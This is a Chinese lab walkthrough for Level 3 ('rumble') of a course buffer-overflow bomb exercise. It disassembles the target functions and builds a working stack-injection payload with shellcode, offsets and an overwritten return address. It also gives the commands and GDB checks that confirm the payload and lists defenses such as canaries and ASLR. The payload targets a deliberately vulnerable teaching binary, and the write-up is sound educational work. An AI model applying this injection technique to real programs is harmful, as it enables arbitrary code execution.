# rumble（扩展）：字符串参数该写什么，放在哪里？

[实验五](../实验五.pdf)的 Level 3 要求 `rumble(char *str)` 被调用，并让 `eval2equal(str, cookie)` 返回真。fizz 的参数只是一个整数，可以紧跟在返回地址后面；rumble 的参数是一个指针，除了参数本身，还得把指针指向的那串字符放进内存。命令都在 `labs/lab05` 目录运行。

调用 `getbuf` 的仍是 `test`：`0x804957f` 的 `call getbuf` 之后是 `0x8049584`，而缓冲区从 `$ebp-0x67` 到返回地址仍是 107 字节。这次多出来的东西是 `rumble` 的字符串参数。

## rumble 把哪两样东西交给比较函数

```sh
objdump -M att --no-show-raw-insn --disassemble=rumble materials/bufbomb
```

```asm
08049514 <rumble>:
 8049514: push   %ebp
 8049515: mov    %esp,%ebp
 8049517: sub    $0x8,%esp
 804951a: mov    0x804d1a0,%eax
 804951f: sub    $0x8,%esp
 8049522: push   %eax
 8049523: push   0x8(%ebp)
 8049526: call   80494ae <eval2equal>
 804952b: add    $0x10,%esp
 804952e: test   %eax,%eax
 8049530: je     8049554 <rumble+0x40>
 ...
 8049548: push   $0x3
 804954a: call   8049dbb <validate>
 ...
 804956c: call   8049130 <exit@plt>
```

`mov 0x804d1a0,%eax` 把 cookie 读进 `%eax`；接着 `push %eax` 是第二个实参，`push 0x8(%ebp)` 把调用者传给 rumble 的字符串指针作为第一个实参，`call eval2equal` 实际执行的是 `eval2equal(str, cookie)`。返回后 `test %eax,%eax` 检查比较结果：返回 0 时 `je 0x8049554` 走 `Misfire`，非零才继续到成功分支，打印 `0x804b0e8` 处的 `"Rumble!: You called rumble(\"%s\")\n"` 并调用 `validate(3)`。两种结果最后都 `exit(0)`，所以得看 `Rumble!` 和 `VALID`。

## eval2equal 把 cookie 变成什么样的文本

```sh
objdump -M att --no-show-raw-insn --disassemble=eval2equal materials/bufbomb
```

```asm
080494ae <eval2equal>:
 80494ae: push   %ebp
 80494af: mov    %esp,%ebp
 80494b1: sub    $0x48,%esp
 80494b4: call   8049230 <random@plt>
 ...
 80494de: mov    %eax,-0xc(%ebp)
 80494e1: sub    $0x4,%esp
 80494e4: push   0xc(%ebp)
 80494e7: push   $0x804b0e3
 80494ec: push   -0xc(%ebp)
 80494ef: call   8049200 <sprintf@plt>
 80494f4: add    $0x10,%esp
 80494f7: sub    $0x4,%esp
 80494fa: push   $0x9
 80494fc: push   -0xc(%ebp)
 80494ff: push   0x8(%ebp)
 8049502: call   80490b0 <memcmp@plt>
 8049507: add    $0x10,%esp
 804950a: test   %eax,%eax
 804950c: sete   %al
 804950f: movzbl %al,%eax
 8049512: leave
 8049513: ret
```

开头 `0x80494b4` 调用 `random()`；后面到 `0x80494de` 的乘、移、减是编译器计算 `random() % 49` 的序列。`lea -0x47(%ebp),%eax` 取栈上一个起始地址，再加上这个 0 到 48 的余数，结果存到 `-0xc(%ebp)`；它的作用只是为 `sprintf` 选一个临时目标，不改变要比较的文本。

`0xc(%ebp)` 是传入的 cookie，`0x8(%ebp)` 是调用者传来的字符串指针，`0x804b0e3` 是格式串的地址。GDB 的 `x/s 0x804b0e3` 显示它是 `"%.8X"`。三个 `push` 的次序说明 `sprintf` 的调用是：

```c
sprintf(dest, "%.8X", cookie);
```

`%X` 打印大写十六进制；`.8` 表示至少 8 位，不足补零；不先加 `0x`。本次 cookie 是 `0x6a64d17e`，恰好写出 8 个字符：

```text
6A64D17E
```

`sprintf` 还会在末尾写一个零。随后 `push $0x9`、`push -0xc(%ebp)`、`push 0x8(%ebp)`，调用的形式是 `memcmp(str, dest, 9)`：把传入字符串和刚生成的 9 字节——8 个字符加结束零——逐个比较。`test %eax,%eax` 后 `sete %al` 把 `memcmp` 结果为零（相等）转成 1，`movzbl` 再把 `%al` 扩展到 `%eax` 返回。所以 `eval2equal` 相等时返回 1；`rumble` 的 `test` 也就走成功分支。少一个零、写成小写 `6a64d17e`，或者写成带 `0x` 的形式，都不符合 `%.8X` 的输出。

## 返回地址后面要再压一个字符串指针

`getbuf` 的返回地址偏移还是 107。但这一次不能让 `getbuf` 直接返回到 `rumble`：`rumble` 的 `0x8(%ebp)` 还没有可用的参数。让返回地址指向缓冲区首地址 `0x55683359`，在那里先执行四条指令，把参数摆好：

```text
push 0x556833b1      # 字符串地址 = 0x55683359 + 88
push 0                # 占位的 rumble 返回地址
push 0x08049514       # rumble 入口
ret
```

`getbuf` 的 `ret` 弹出缓冲区地址之后，`%esp` 指向旧 `%ebp+8`。第一条 `push` 把字符串地址压到栈上；第二条 `push 0` 是 `rumble` 将来返回时要用的地址（它最后会 `exit(0)`，用不到）；第三条 `push $0x08049514` 把 `rumble` 入口压到栈顶；最后的 `ret` 把它弹进 `%eip`，此时 `%esp` 正好指向那个 0。接着 `rumble` 的 `push %ebp; mov %esp,%ebp` 建立新帧，它的 `0x8(%ebp)` 就是第一次 push 的字符串地址 `0x556833b1`，而不是我们写上去的某个整数。

从缓冲区首字节 `0x55683359` 到偏移 88 的地址是 `0x556833b1`。输入内容按偏移排列为：0–15 是上面的机器码，16–87 用 `0x90` 填满，88–96 是 `6A64D17E\0` 共 9 字节，97–106 继续填 `0x90`，107–110 写缓冲区首地址 `59 33 68 55`。总长仍是 111 字节。

## 字符串为什么放在偏移 88

先把它放在偏移 32 时，`eval2equal` 确实返回了 1，`validate(3)` 也打印了 `VALID`；但紧接着 `printf("...%s...", str)` 时，自己调用的栈空间把较低地址处的字符串写坏了，屏幕上 `Rumble!` 行的字符串成了乱码。**`VALID` 说明前面的比较通过，却不能证明最后的成功消息还正确。**

把字符串改放到偏移 88（地址 `0x556833b1`）后，它在 `printf` 完成前始终保持原样，才看到完整的 `Rumble!: You called rumble("6A64D17E")`。这个偏移与编译器生成的栈使用方式有关；换编译器、编译选项或调用路径后要重新验证。要让上面的安排成立，`Gets` 还得能把输入里的零字节写进栈：它用 `getc` 逐次读取，只在换行或文件结束时停，不把数据中间的 `0` 当作输入结束。

## 用原程序确认

[make_payload.py](make_payload.py) 把上面的代码、填充、`6A64D17E\0` 和返回地址依次写成十六进制文本；`materials/hex2raw` 再把 `"36 41 ..."` 这样的两字符一组转成真正的字节。推完后运行：

```sh
make -B build/t04-rumble.hex
materials/hex2raw < build/t04-rumble.hex > /tmp/lab05-rumble.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-rumble.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Rumble!: You called rumble("6A64D17E")
VALID
NICE JOB!
exit=0
```

这里字符串是大写 `6A64D17E`，并且 `VALID` 后还有 `NICE JOB!`。如果只搜 `VALID`，偏移 32 的旧输入也会让它出现；要确认这一关真的对，必须同时看到完整的 `Rumble!` 行。

## 在 GDB 里看参数指针和比较结果

```gdb
set pagination off
break *0x8049526
break *0x804952e
run -u 20241003223 < /tmp/lab05-rumble.raw
x/wx $esp
x/s *(char**)$esp
x/16bx *(char**)$esp
continue
p $eax
x/s *(char**)($ebp+8)
continue
```

```text
Breakpoint 1, 0x08049526 in rumble ()
0x556833a4 <_reserved+1033124>:	0x556833b1
0x556833b1 <_reserved+1033137>:	"6A64D17E"
0x556833b1 <_reserved+1033137>:	0x36	0x41	0x36	0x34	0x44	0x31	0x37	0x45
0x556833b9 <_reserved+1033145>:	0x00	0x90	0x90	0x90	0x90	0x90	0x90	0x00
Breakpoint 2, 0x0804952e in rumble ()
$1 = 1
0x556833b1 <_reserved+1033137>:	"6A64D17E"
```

第一处停在 `call eval2equal` 前，`$esp` 最上方是刚压入的第一个实参 `0x556833b1`，`x/s` 显示那串大写十六进制。`x/16bx` 里第 9 个字节是 `0x00`，就是给 `memcmp` 的第 9 个比较字节。第二处 `%eax = 1`，说明比较返回真；再读 `0x8(%ebp)` 仍能拿到同一个字符串。

## 长度与容量在这里指什么

`6A64D17E` 的有效长度是 8 个字符，加上结尾零占 9 字节；`getbuf` 的数组有 103 字节容量。`Gets` 不知道这个容量，也没有把它和输入长度比较，所以字符串放在哪里、覆盖返回地址及之后哪些槽，全由输入里的偏移决定。`memcmp` 固定只比较 9 字节，`rumble` 的 `%s` 也依赖结尾零停下——少写这个零，比较和打印都会出错。把 `Gets` 换成带目标大小的输入函数并检查长度能直接阻止越界；栈金丝雀能在返回前发现返回地址被改写；撤销缓冲区所在的 `rwxp` 映射的可执行权限能阻止栈上机器码执行；PIE 和 ASLR 会削弱写死的绝对地址。`eval2equal` 的检查发生在控制流已经进入 `rumble` 之后，不能替代 `getbuf` 的边界检查。

[源码](make_payload.py) · [配套说明](../details/t04-rumble.md) · [上题](../t03-bang/README.md) · [实验目录](../README.md)
